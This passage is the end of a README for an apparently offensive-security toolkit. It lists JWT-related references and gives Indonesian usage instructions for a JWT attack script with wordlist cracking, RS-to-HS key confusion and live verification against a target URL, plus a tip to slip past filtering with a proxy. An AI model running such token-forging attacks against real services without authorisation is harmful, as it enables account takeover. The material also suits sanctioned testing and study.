  offline cracking workflow and benchmark figures.
  https://hashcat.net/wiki/doku.php?id=example_hashes
- CVE-2022-21449 — Java ECDSA signature verification flaw (the "Psychic
  Signatures" issue), the mechanism reference for the all-zero ES256
  signature test.
  https://nvd.nist.gov/vuln/detail/CVE-2022-21449

- RFC 9068 — JSON Web Token (JWT) Profile for OAuth 2.0 Access
  Tokens. The `at+jwt` explicit-typing profile behind the
  token-type confusion tests.
  https://www.rfc-editor.org/rfc/rfc9068
- OWASP Cheat Sheet Series — JSON Web Token Cheat Sheet.
  Implementation guidance on algorithm pinning, storage, and
  revocation trade-offs, complementing the Java-specific sheet.
  https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_Cheat_Sheet.html
- OpenID Foundation — OpenID Connect Core 1.0. ID Token
  validation rules (`iss`, `aud`, `exp`, nonce) that verifiers
  under test are usually implementing.
  https://openid.net/specs/openid-connect-core-1_0.html

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*

<!-- usage:start -->


## Paket skrip — cara pakai

offensive-jwt - JSON Web Token attack operator.

**Prasyarat:** Python 3.9+ dan repo ini sudah di-clone. Tidak ada dependensi
eksternal; semua modul memakai stdlib. Skrip berjalan sama di Android (Termux atau
Harness), Linux, macOS dan Windows — shell dan path dipilih otomatis lewat
`mred.sysinfo`.

Berkas alat: `scripts/offensive_jwt.py`

### Langkah 1 — cek alatnya ada

```bash
python3 tools/muse-run.py jwt --help
```

Sinopsis: `usage: offensive_jwt [-h] [--wordlist WORDLIST] [--set [SET ...]] [--pubkey PUBKEY] [--url URL] [--verify] [--evidence EVIDENCE] token`

### Langkah 2 — jalankan dari root repo

```bash
python3 tools/muse-run.py jwt 'eyJhbGciOi...'
```

Tambahkan `--evidence ./evidence` untuk menyimpan bukti JSONL/TSV berstempel
waktu. Semua temuan yang mau masuk laporan harus lewat folder ini.

```bash
python3 tools/muse-run.py jwt --evidence ./evidence
```

### Langkah 3 — baca hasilnya

- exit code `0` = alat selesai, bukan berarti target rentan
- exit code `1` = gagal jalan (argumen salah, target tidak merespons, atau nol temuan)
- output manusia ada di stdout, bukti mesin ada di `evidence/`

### Opsi

| Opsi | Arti |
|---|---|
| `--help` | show this help message and exit |
| `--wordlist WORDLIST` | — |
| `--pubkey PUBKEY` | PEM publik untuk RS->HS |
| `--url URL` | endpoint untuk --verify |
| `--verify` | — |
| `--evidence EVIDENCE` | — |

### Kalau gagal

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `tidak ada script` | nama salah | `python3 tools/muse-run.py --list` |
| timeout | target lambat / filter | naikkan `--timeout`, pakai proxy |
| `ModuleNotFoundError: mred` | dijalankan bukan dari root | `cd` ke root repo |
| nol temuan | bisa jadi target aman | cek manual sebelum menyimpulkan |
<!-- usage:end -->
